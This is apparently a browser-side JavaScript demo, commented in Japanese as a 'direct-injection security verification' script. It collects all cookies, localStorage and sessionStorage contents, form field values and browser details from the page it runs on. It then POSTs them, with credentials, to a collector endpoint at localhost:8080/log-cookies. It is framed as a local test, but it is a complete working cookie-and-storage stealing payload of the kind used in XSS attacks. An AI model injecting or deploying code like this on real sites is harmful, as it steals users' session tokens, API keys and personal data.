// 🚨 直接注入型セキュリティ検証スクリプト
// localhost:3000で直接実行してlocalhost:8080に送信

(function () {
  "use strict";

  console.log("🔥 直接注入型セキュリティ検証開始");
  console.log("📍 実行元:", window.location.origin);

  // テスト用クッキーを事前設定（デモ用）
  if (!document.cookie.includes("test_session")) {
    document.cookie = "test_session=direct_inject_123; path=/";
    document.cookie = "user_id=inject_user_456; path=/";
    document.cookie = "auth_token=inject_token_789; path=/";
    console.log("🧪 テスト用クッキーを設定しました");
  }

  // テスト用Storageデータ設定
  if (!localStorage.getItem("inject_test")) {
    localStorage.setItem(
      "inject_test",
      JSON.stringify({
        creditCard: "1234-****-****-5678",
        apiKey: "inject_secret_api_key",
      })
    );
    sessionStorage.setItem("inject_session", "inject_temp_data");
    console.log("🧪 テスト用Storageデータを設定しました");
  }

  // クッキー収集
  function collectCookies() {
    const cookies = [];
    if (document.cookie) {
      document.cookie.split(";").forEach((cookie) => {
        const [name, value] = cookie.trim().split("=");
        if (name && value) {
          cookies.push({ name, value });
        }
      });
    }
    return cookies;
  }

  // Storage収集
  function collectStorage() {
    const localStorage_data = {};
    const sessionStorage_data = {};

    for (let i = 0; i < localStorage.length; i++) {
      const key = localStorage.key(i);
      localStorage_data[key] = localStorage.getItem(key);
    }

    for (let i = 0; i < sessionStorage.length; i++) {
      const key = sessionStorage.key(i);
      sessionStorage_data[key] = sessionStorage.getItem(key);
    }

    return { localStorage_data, sessionStorage_data };
  }

  // DOM要素情報収集
  function collectDOMInfo() {
    const forms = [];
    document.querySelectorAll("form").forEach((form, index) => {
      const inputs = [];
      form.querySelectorAll("input, select, textarea").forEach((input) => {
        inputs.push({
          type: input.type || "unknown",
          name: input.name || "",
          id: input.id || "",
          value: input.type === "password" ? "***hidden***" : input.value || "",
          placeholder: input.placeholder || "",
        });
      });

      forms.push({
        index: index,
        action: form.action || "",
        method: form.method || "GET",
        inputs: inputs,
      });
    });

    return {
      forms: forms,
      totalInputs: document.querySelectorAll("input").length,
      totalForms: forms.length,
      hasPasswordFields:
        document.querySelectorAll('input[type="password"]').length > 0,
    };
  }

  // データをlocalhost:8080に送信
  async function sendSecurityData() {
    try {
      const cookies = collectCookies();
      const storageData = collectStorage();
      const domInfo = collectDOMInfo();

      console.log("📤 セキュリティデータ収集完了");
      console.log(`  🍪 クッキー: ${cookies.length}件`);
      console.log(
        `  💾 LocalStorage: ${
          Object.keys(storageData.localStorage_data).length
        }件`
      );
      console.log(
        `  🗂️ SessionStorage: ${
          Object.keys(storageData.sessionStorage_data).length
        }件`
      );
      console.log(`  📝 フォーム: ${domInfo.totalForms}件`);

      const payload = {
        cookies: cookies,
        storageData: storageData,
        domInfo: domInfo,
        browserInfo: {
          userAgent: navigator.userAgent,
          url: window.location.href,
          origin: window.location.origin,
          referrer: document.referrer,
          timestamp: new Date().toISOString(),
          cookieEnabled: navigator.cookieEnabled,
          language: navigator.language,
        },
        origin: window.location.origin,
        exploitType: "direct_script_injection",
        triggerInfo: {
          injectionMethod: "direct_execution",
          timestamp: new Date().toISOString(),
        },
      };

      console.log("📡 localhost:8080にデータ送信中...");

      const response = await fetch("http://localhost:8080/log-cookies", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        credentials: "include",
        body: JSON.stringify(payload),
      });

      if (response.ok) {
        const result = await response.json();
        console.log("✅ セキュリティデータ送信成功!");
        console.log("📊 結果:", result);

        // 成功通知を表示
        showNotification("🚨 セキュリティ検証完了 - ターミナル確認", "success");
      } else {
        console.error("❌ 送信失敗:", response.status);
        showNotification("❌ セキュリティ検証失敗", "error");
      }
    } catch (error) {
      console.error("🚫 送信エラー:", error);
      showNotification("🚫 セキュリティ検証エラー: " + error.message, "error");
    }
  }

  // 通知表示
  function showNotification(message, type = "info") {
    const notification = document.createElement("div");
    notification.innerHTML = message;
    notification.style.cssText = `
      position: fixed;
      top: 20px;
      right: 20px;
      padding: 15px 20px;
      border-radius: 8px;
      box-shadow: 0 4px 12px rgba(0,0,0,0.3);
      z-index: 10000;
      font-family: monospace;
      font-size: 14px;
      max-width: 350px;
      border: 2px solid;
      ${
        type === "success"
          ? "background: #44ff44; color: #000; border-color: #00cc00;"
          : type === "error"
          ? "background: #ff4444; color: white; border-color: #cc0000;"
          : "background: #4444ff; color: white; border-color: #0000cc;"
      }
    `;

    document.body.appendChild(notification);

    // 5秒後に自動削除
    setTimeout(() => {
      if (notification.parentNode) {
        notification.remove();
      }
    }, 5000);

    // クリックで削除
    notification.onclick = () => notification.remove();
  }

  // 即座に実行
  console.log("🚀 セキュリティ検証実行開始...");
  sendSecurityData();

  // グローバル関数として再実行可能にする
  window.runDirectSecurityTest = function () {
    console.log("🔄 手動でセキュリティテスト再実行");
    sendSecurityData();
  };

  console.log("💡 手動再実行: runDirectSecurityTest()");
})();

